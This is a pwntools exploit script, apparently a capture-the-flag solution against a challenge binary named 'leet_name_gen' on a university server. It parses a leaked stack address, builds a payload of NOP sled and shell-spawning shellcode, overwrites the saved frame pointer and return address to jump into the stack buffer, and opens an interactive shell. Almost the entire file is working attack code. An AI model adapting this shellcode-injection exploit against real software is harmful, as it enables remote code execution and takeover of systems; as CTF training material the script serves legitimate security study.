#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# This exploit template was generated via:
# $ pwn template leet_name_gen
from pwn import *

# Set up pwntools for the correct architecture
exe = context.binary = ELF(args.EXE or 'leet_name_gen')

# Many built-in settings can be controlled on the command-line and show up
# in "args".  For example, to dump all data sent/received, and disable ASLR
# for all created processes...
# ./exploit.py DEBUG NOASLR



def start(argv=[], *a, **kw):
    '''Start the exploit against the target.'''
    if args.GDB:
        return gdb.debug([exe.path] + argv, gdbscript=gdbscript, *a, **kw)
    else:
        return process([exe.path] + argv, *a, **kw)

# Specify your GDB script here for debugging
# GDB will be launched if the exploit is run via e.g.
# ./exploit.py GDB
gdbscript = '''
tbreak main
continue
'''.format(**locals())

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     amd64-64-little
# RELRO:      Partial RELRO
# Stack:      No canary found
# NX:         NX unknown - GNU_STACK missing
# PIE:        No PIE (0x400000)
# Stack:      Executable
# RWX:        Has RWX segments
# Stripped:   No


io = start()
# io = newRC('nc cyberchallenge.diag.uniroma1.it 5039')

print(io.recvuntil(b'License code ').decode())
v4_addr = eval(io.recv(16).decode())
print(v4_addr)
print(io.recvuntil(b'>> ').decode())

# leak is effective address of v4 stack variabile 

offset = 64
nulls  = 3
nops   = 16 - nulls
prefix = b'\x00' * nulls
sc 	   = asm(shellcraft.sh())

rop = ROP(exe)
ret = rop.find_gadget(['ret'])[0]

payload  = b''
payload += prefix
payload += b'\x90' * nops
payload += sc
# payload += b'\x90' * (offset - len(sc) - nulls - nops) # 64
payload += p64(v4_addr + 0x40)	# overwrite rbp w/ not garbagio
# stack alignment
# payload += p64(ret)
payload += p64(v4_addr + 0x10)	# overwrite rip
# payload += p64(0x0)

assert b' '  not in payload
assert b'\n' not in payload
assert b'\t' not in payload


print(payload)
io.sendline(payload)
# io.send(payload)
# io.sendline()

print(io.clean().decode())

io.interactive()